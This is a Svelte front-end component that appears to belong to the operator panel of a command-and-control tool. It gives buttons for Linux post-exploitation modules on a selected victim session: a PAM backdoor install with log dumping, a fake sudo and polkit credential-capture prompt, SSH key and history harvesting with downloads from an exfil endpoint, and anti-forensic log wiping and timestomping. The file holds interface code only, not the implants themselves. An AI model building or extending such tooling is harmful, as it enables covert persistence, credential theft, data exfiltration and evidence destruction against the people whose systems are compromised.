<script>
  import { liveEvents } from '../../lib/stores.js'

  export let linAfTimestompRef
  export let linAfTimestompTarget
  export let linAfUser
  export let linFakeSudoPolkitText
  export let lockedByOther
  export let selCaps
  export let selectedSid
  export let triggerCmd
  export let triggerFeedback
  import { api } from '../../lib/api.js'
  import { fetchDownload, fmtTs, formatBytes } from '../../lib/utils.js'
</script>

      <div class="text-file-wrap">
        {#if !selectedSid}
          <div class="empty-msg padded">Select a session first.</div>
        {:else}

        {#if selCaps.has('pam')}
        <div class="toolbar" style="flex-wrap:wrap;gap:0.4rem">
          <span class="info-txt" style="font-size:0.7rem;text-transform:uppercase;letter-spacing:0.05em;opacity:0.6">PAM Backdoor</span>
          <button class="tbtn" disabled={lockedByOther} on:click={() => triggerCmd('pam', 'pam:install')}>Install</button>
          <button class="tbtn" disabled={lockedByOther} on:click={() => triggerCmd('pam', 'pam:remove')}>Remove</button>
          <button class="tbtn" disabled={lockedByOther} on:click={() => triggerCmd('pam', 'pam:status')}>Status</button>
          <button class="tbtn" disabled={lockedByOther} on:click={() => triggerCmd('pam', 'pam:logs')}>Dump Logs</button>
          <button class="tbtn" disabled={lockedByOther} on:click={() => triggerCmd('pam', 'pam:clear_logs')}>Clear Logs</button>
          {#if triggerFeedback['pam']}<span class="ok-badge">sent</span>{/if}
        </div>
        {/if}

        {#if selCaps.has('fakesudo')}
        <div class="toolbar" style="flex-wrap:wrap;gap:0.4rem;margin-top:0.4rem">
          <span class="info-txt" style="font-size:0.7rem;text-transform:uppercase;letter-spacing:0.05em;opacity:0.6">Fake Sudo</span>
          <button class="tbtn" disabled={lockedByOther} on:click={() => triggerCmd('fakesudo', 'install')}>Install</button>
          <button class="tbtn" disabled={lockedByOther} on:click={() => triggerCmd('fakesudo', 'uninstall')}>Uninstall</button>
          <button class="tbtn" disabled={lockedByOther} on:click={() => triggerCmd('fakesudo', 'status')}>Status</button>
          <button class="tbtn" disabled={lockedByOther} on:click={() => triggerCmd('fakesudo', 'flush')}>Flush Creds</button>
          {#if triggerFeedback['fakesudo']}<span class="ok-badge">sent</span>{/if}
        </div>
        <div class="toolbar" style="border-top:none;padding-top:0;flex-wrap:wrap;gap:0.4rem">
          <input class="tg-input" type="text" bind:value={linFakeSudoPolkitText} placeholder="polkit dialog message" style="flex:1;max-width:340px" />
          <button class="tbtn" disabled={!linFakeSudoPolkitText.trim() || lockedByOther}
            on:click={() => { triggerCmd('fakesudo', 'polkit:' + linFakeSudoPolkitText.trim()); linFakeSudoPolkitText = '' }}>Trigger Polkit Dialog</button>
          <span class="info-txt" style="font-size:0.68rem;opacity:0.5">Requires DISPLAY on target</span>
        </div>
        {/if}

        {#if selCaps.has('ssh_harvest')}
        <div class="toolbar" style="flex-wrap:wrap;gap:0.4rem;margin-top:0.4rem">
          <span class="info-txt" style="font-size:0.7rem;text-transform:uppercase;letter-spacing:0.05em;opacity:0.6">SSH Harvest</span>
          <button class="tbtn" disabled={lockedByOther} on:click={() => triggerCmd('ssh_harvest')}>Harvest Keys</button>
          {#if triggerFeedback['ssh_harvest']}<span class="ok-badge">sent</span>{/if}
        </div>
        {#each $liveEvents.filter(e => e.tag === 'SSH_HARVEST' && e.session === selectedSid) as ev}
        <div class="tfile-item">
          <div class="tfile-head">
            <span class="tfile-name">{ev.filename || 'ssh_harvest.txt'}</span>
            <span class="tfile-meta">{fmtTs(ev.ts)} · {formatBytes(ev.size ?? 0)}</span>
            {#if ev.rel_path}
            <button class="icon-btn" on:click={() => fetchDownload(`/api/exfil/file/${ev.rel_path}`, ev.filename || 'ssh_harvest.txt')}>↓</button>
            {/if}
          </div>
        </div>
        {/each}
        {#if $liveEvents.filter(e => e.tag === 'SSH_HARVEST' && e.session === selectedSid).length === 0}
          <div class="empty-msg" style="padding:0.4rem 0.8rem;font-size:0.75rem;opacity:0.5">No results yet — click Harvest Keys to collect SSH keys, configs, and history.</div>
        {/if}
        {/if}

        {#if selCaps.has('antiforensics')}
        <div class="toolbar" style="flex-wrap:wrap;gap:0.4rem;margin-top:0.4rem">
          <span class="info-txt" style="font-size:0.7rem;text-transform:uppercase;letter-spacing:0.05em;opacity:0.6">Anti-forensics</span>
          <button class="tbtn" disabled={lockedByOther} on:click={() => triggerCmd('antiforensics', 'status')}>Status</button>
          {#if triggerFeedback['antiforensics']}<span class="ok-badge">sent</span>{/if}
        </div>
        <div class="toolbar" style="border-top:none;padding-top:0;flex-wrap:wrap;gap:0.4rem">
          <input class="tg-input" type="text" bind:value={linAfUser} placeholder="username (for log cleaning)" style="flex:1;max-width:260px" />
          <button class="tbtn" disabled={lockedByOther} on:click={() => triggerCmd('antiforensics', linAfUser.trim() ? 'clean:all:' + linAfUser.trim() : 'clean:all')}>Clean All</button>
          <button class="tbtn" disabled={lockedByOther} on:click={() => triggerCmd('antiforensics', linAfUser.trim() ? 'clean:utmp:' + linAfUser.trim() : 'clean:utmp')}>utmp</button>
          <button class="tbtn" disabled={lockedByOther} on:click={() => triggerCmd('antiforensics', linAfUser.trim() ? 'clean:wtmp:' + linAfUser.trim() : 'clean:wtmp')}>wtmp</button>
          <button class="tbtn" disabled={lockedByOther} on:click={() => triggerCmd('antiforensics', linAfUser.trim() ? 'clean:btmp:' + linAfUser.trim() : 'clean:btmp')}>btmp</button>
          <button class="tbtn" disabled={lockedByOther} on:click={() => triggerCmd('antiforensics', linAfUser.trim() ? 'clean:lastlog:' + linAfUser.trim() : 'clean:lastlog')}>lastlog</button>
          <button class="tbtn" disabled={lockedByOther} on:click={() => triggerCmd('antiforensics', linAfUser.trim() ? 'clean:auth:' + linAfUser.trim() : 'clean:auth')}>auth.log</button>
        </div>
        <div class="toolbar" style="border-top:none;padding-top:0;flex-wrap:wrap;gap:0.4rem">
          <input class="tg-input" type="text" bind:value={linAfTimestompTarget} placeholder="target path" style="flex:1;min-width:160px" />
          <input class="tg-input" type="text" bind:value={linAfTimestompRef} placeholder="reference path" style="flex:1;min-width:160px" />
          <button class="tbtn" disabled={!linAfTimestompTarget.trim() || !linAfTimestompRef.trim() || lockedByOther}
            on:click={() => { triggerCmd('antiforensics', 'timestomp_match:' + linAfTimestompTarget.trim() + ':' + linAfTimestompRef.trim()); linAfTimestompTarget=''; linAfTimestompRef='' }}>Match Timestamps</button>
        </div>
        {/if}

        {#if !selCaps.has('pam') && !selCaps.has('fakesudo') && !selCaps.has('ssh_harvest') && !selCaps.has('antiforensics')}
          <div class="empty-msg padded">No Linux tools enabled in this build. Enable pam, fakesudo, ssh_harvest, or antiforensics in the build config.</div>
        {/if}

        {/if}
      </div>

<style>
  .toolbar {
    display: flex;
    align-items: center;
    gap: 0.5rem;
    padding: 0.5rem 0.75rem;
    border-bottom: 1px solid var(--border);
    flex-shrink: 0;
    flex-wrap: wrap;
    background: var(--bg-2);
  }
  .text-file-wrap, .audio-wrap, .exfil-wrap, .payload-wrap, .load-wrap, .files-wrap, .remote-wrap {
    flex: 1; overflow-y: auto; display: flex; flex-direction: column
  }
  .tfile-item { border-bottom: 1px solid #1e1e1e }
  .tfile-head {
    display: flex;
    align-items: center;
    gap: 8px;
    padding: 0.45rem 0.75rem;
    background: var(--bg-2);
  }
  .tfile-head.clickable { cursor: pointer }
  .tfile-head.clickable:hover { background: var(--bg-3) }
  .tfile-name { font-family:var(--mono); font-size:0.72rem; color:var(--text-2); flex:1 }
  .tfile-meta { font-family:var(--mono); font-size:0.62rem; color:var(--text-3) }


  .upload-lbl.disabled { opacity: 0.4; cursor: not-allowed }
</style>
